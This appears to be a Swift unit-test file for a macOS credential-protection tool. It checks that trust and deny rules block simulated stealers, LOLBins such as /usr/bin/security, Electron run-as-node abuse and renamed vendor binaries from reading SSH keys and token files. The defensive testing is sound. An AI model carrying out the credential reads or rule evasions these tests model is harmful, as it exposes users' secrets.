            let actor = ProcessInfoRecord(
                pid: 92_010,
                executablePath: lolbinPath,
                processName: name,
                codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true, cdHash: "hash-\(name)")
            )
            let ev = AccessEvent(
                actor: actor,
                vaultID: "shell.ssh",
                vaultName: "SSH Keys (.ssh)",
                vaultCategory: .shellCredential,
                touchedPath: "\(home)/.ssh/id_ed25519",
                verdict: .held,
                threatKind: .unauthorizedVaultAccess,
                reason: "Test",
                isProcessCurrentlyHeld: true
            )
            let state = AlertActionState(event: ev, lang: .english)
            XCTAssertFalse(state.canAllowAlways, "\(name) must not offer Always Trust")
            XCTAssertFalse(state.canAllowAllVaults, "\(name) must not offer All Vaults Trust")
            XCTAssertTrue(state.canAllowRepeat, "\(name) must still allow timed vault-scoped grants")

            let permRule = TrustRule(executablePath: lolbinPath, processName: name, vaultID: "shell.ssh", action: .allow)
            XCTAssertFalse(permRule.matches(actor: actor, targetVaultID: "shell.ssh"), "Permanent LOLBin rule must not match")
            let allVaultsTimed = TrustRule(
                executablePath: lolbinPath,
                processName: name,
                vaultID: nil,
                action: .allow,
                expiresAt: Date().addingTimeInterval(300)
            )
            XCTAssertFalse(allVaultsTimed.matches(actor: actor, targetVaultID: "shell.ssh"), "Unscoped All-Vaults LOLBin rule must not match")
            let scopedTimed = TrustRule(
                executablePath: lolbinPath,
                processName: name,
                vaultID: "shell.ssh",
                action: .allow,
                expiresAt: Date().addingTimeInterval(300),
                executableCDHash: "hash-\(name)"
            )
            XCTAssertTrue(scopedTimed.matches(actor: actor, targetVaultID: "shell.ssh"), "Timed vault-scoped LOLBin rule must work")
        }

        // 6. Volatile arm64 linker ad-hoc `<name>-55554944<32-hex-UUID>` identifiers are omitted from `.deny` rules
        //    and recompiled binaries at the blocked path never evade `.deny` (`CWE-863`)!
        let adHocBuild1 = ProcessInfoRecord(
            pid: 92_020,
            executablePath: "/tmp/custom_stealer",
            processName: "custom_stealer",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isAdHoc: true,
                bundleID: "custom_stealer-555549440123456789abcdef0123456789abcdef",
                cdHash: "cdhash-build-1"
            )
        )
        let denyTriggerEvent = AccessEvent(
            actor: adHocBuild1,
            vaultID: "shell.ssh",
            vaultName: "SSH Keys (.ssh)",
            vaultCategory: .shellCredential,
            touchedPath: "\(home)/.ssh/id_ed25519",
            verdict: .held,
            threatKind: .unauthorizedVaultAccess,
            reason: "Test",
            isProcessCurrentlyHeld: false,
            intervention: .exited
        )
        coordinator.ingestDetectedEvent(denyTriggerEvent)
        coordinator.denyAndKillEvent(denyTriggerEvent, createPermanentBlockRule: true)
        let createdDeny = try XCTUnwrap(coordinator.trustRules.first { $0.action == .deny })
        XCTAssertNil(createdDeny.bundleID, "Volatile arm64 linker ad-hoc identifier must be stripped from .deny rule")
        XCTAssertNil(createdDeny.teamID)

        var adHocBuild2Recompiled = adHocBuild1
        adHocBuild2Recompiled.codeSignature.bundleID = "custom_stealer-55554944fedcba9876543210fedcba9876543210"
        adHocBuild2Recompiled.codeSignature.cdHash = "cdhash-build-2"
        XCTAssertTrue(
            createdDeny.matches(actor: adHocBuild2Recompiled, targetVaultID: "shell.ssh"),
            "Recompiled ad-hoc binary at the blocked path must remain blocked by permanent .deny rule"
        )
    }

    func testSweepCommit2ElectronNestingCustomHierarchyVendorCLIRenamingBunScopingAndKeychainHops() throws {
        let fm = FileManager.default
        let tempDir = fm.temporaryDirectory.appendingPathComponent("tb-sweep-c2-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: tempDir) }

        // 1. Nested `.app/` wrapper and standalone `Helper.app` alongside sibling `Electron Framework.framework`
        //    must both be detected by `isElectronBundleExecutable` so `ELECTRON_RUN_AS_NODE=1` is caught (`CWE-706`, `CWE-426`).
        let nestedExec = tempDir.appendingPathComponent("wrap.app/Signal.app/Contents/MacOS/Signal")
        let nestedFramework = tempDir.appendingPathComponent("wrap.app/Signal.app/Contents/Frameworks/Electron Framework.framework")
        try fm.createDirectory(at: nestedExec.deletingLastPathComponent(), withIntermediateDirectories: true)
        try fm.createDirectory(at: nestedFramework, withIntermediateDirectories: true)
        try "#!/bin/sh\n".write(to: nestedExec, atomically: true, encoding: .utf8)
        XCTAssertTrue(ProcessInspector.isElectronBundleExecutable(nestedExec.path))

        let stageDir = tempDir.appendingPathComponent("stage", isDirectory: true)
        let helperExec = stageDir.appendingPathComponent("Signal Helper.app/Contents/MacOS/Signal Helper")
        let siblingFramework = stageDir.appendingPathComponent("Electron Framework.framework")
        try fm.createDirectory(at: helperExec.deletingLastPathComponent(), withIntermediateDirectories: true)
        try fm.createDirectory(at: siblingFramework, withIntermediateDirectories: true)
        try "#!/bin/sh\n".write(to: helperExec, atomically: true, encoding: .utf8)
        XCTAssertTrue(ProcessInspector.isElectronBundleExecutable(helperExec.path))

        // 2. Vendor-signed runtime binary (`org.python.python` signed by Google `EQHXZ8M8AV`, or `com.microsoft.powershell`
        //    signed by Microsoft `UBF8T346G9`) renamed to `gcloud` / `az` must be rejected (`CWE-290`).
        XCTAssertTrue(PolicyEngine.matchesVerifiedCLIVendorTeam(processName: "gcloud", teamID: "EQHXZ8M8AV", signingIdentifier: "gcloud"))
        XCTAssertFalse(
            PolicyEngine.matchesVerifiedCLIVendorTeam(processName: "gcloud", teamID: "EQHXZ8M8AV", signingIdentifier: "org.python.python"),
            "Vendor-signed Python runtime renamed to gcloud must be rejected"
        )
        XCTAssertFalse(
            PolicyEngine.matchesVerifiedCLIVendorTeam(processName: "az", teamID: "UBF8T346G9", signingIdentifier: "com.microsoft.powershell"),
            "Vendor-signed PowerShell runtime renamed to az must be rejected"
        )

        // 3. Custom vault hierarchy: broad parent custom vault must never shadow narrower built-in vaults or `pm.thieftblock`,
        //    and `isSupportedCustomVaultPath` must reject `~`, `~/Library`, and `pm.thieftblock` (`CWE-863`).
        XCTAssertFalse(ProtectionCoordinator.isSupportedCustomVaultPath("~", homeDirectory: home))
        XCTAssertFalse(ProtectionCoordinator.isSupportedCustomVaultPath("\(home)/Library", homeDirectory: home))
        XCTAssertFalse(ProtectionCoordinator.isSupportedCustomVaultPath("\(home)/Library/Application Support/ThieftBlock", homeDirectory: home))

        let parentWorkCustom = ProtectedVault(
            id: "custom.parent",
            name: "Parent Folder",
            vendor: "Custom",
            category: .custom,
            iconSymbol: "lock.doc.fill",
            accentHex: "#BF5AF2",
            monitoredPaths: ["\(home)"],
            ownerMatcher: OwnerMatcher(allowedExecutableNames: ["mytool"])
        )
        let exactThieftBlockShadow = ProtectedVault(
            id: "custom.shadow_self",
            name: "Shadow Self",
            vendor: "Custom",
            category: .custom,
            iconSymbol: "lock.doc.fill",
            accentHex: "#BF5AF2",
            monitoredPaths: ["\(home)/Library/Application Support/ThieftBlock/Config"],
            ownerMatcher: OwnerMatcher(allowedExecutableNames: ["mytool"])
        )
        let combinedVaults = vaults + [parentWorkCustom, exactThieftBlockShadow]
        XCTAssertEqual(
            engine.matchingVault(forPath: "\(home)/.ssh/id_ed25519", in: combinedVaults, homeDirectory: home)?.id,
            "shell.ssh",
            "Narrower built-in vault must win over broader parent custom vault"
        )
        XCTAssertEqual(
            engine.matchingVault(forPath: "\(home)/Library/Application Support/ThieftBlock/Config/config.json", in: combinedVaults, homeDirectory: home)?.id,
            "pm.thieftblock",
            "pm.thieftblock must never be shadowed even by an exact-path custom vault"
        )

        // 4. Grouped CLI `TrustRule` on `shell.tokens` for Homebrew `gh` cannot bleed into `~/.npmrc` (`CWE-863`).
        let brewGH = ProcessInfoRecord(
            pid: 94_503,
            executablePath: "/opt/homebrew/Cellar/gh/2.65.0/bin/gh",
            processName: "gh",
            arguments: ["gh", "pr", "list"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: true, bundleID: "gh", cdHash: "gh-hash")
        )
        let ghRule = TrustRule(
            executablePath: brewGH.executablePath,
            processName: "gh",
            bundleID: "gh",
            vaultID: "shell.tokens",
            action: .allow,
            executableCDHash: "gh-hash"
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: brewGH, touchedPath: "\(home)/.config/gh/hosts.yml", vaults: vaults, rules: [ghRule], homeDirectory: home)?.verdict,
            .allowed
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: brewGH, touchedPath: "\(home)/.npmrc", vaults: vaults, rules: [ghRule], homeDirectory: home)?.verdict,
            .held,
            "Grouped shell.tokens rule for gh must not authorize reading ~/.npmrc"
        )

        // 5. `/usr/bin/security` must be treated as a generic system LOLBin (blocking permanent / All Vaults rules without KeychainLookupScope).
        XCTAssertTrue(ProcessInfoRecord.isGenericReaderOrExfiltrationLOLBin(executablePath: "/usr/bin/security", processName: "security"))
    }
}
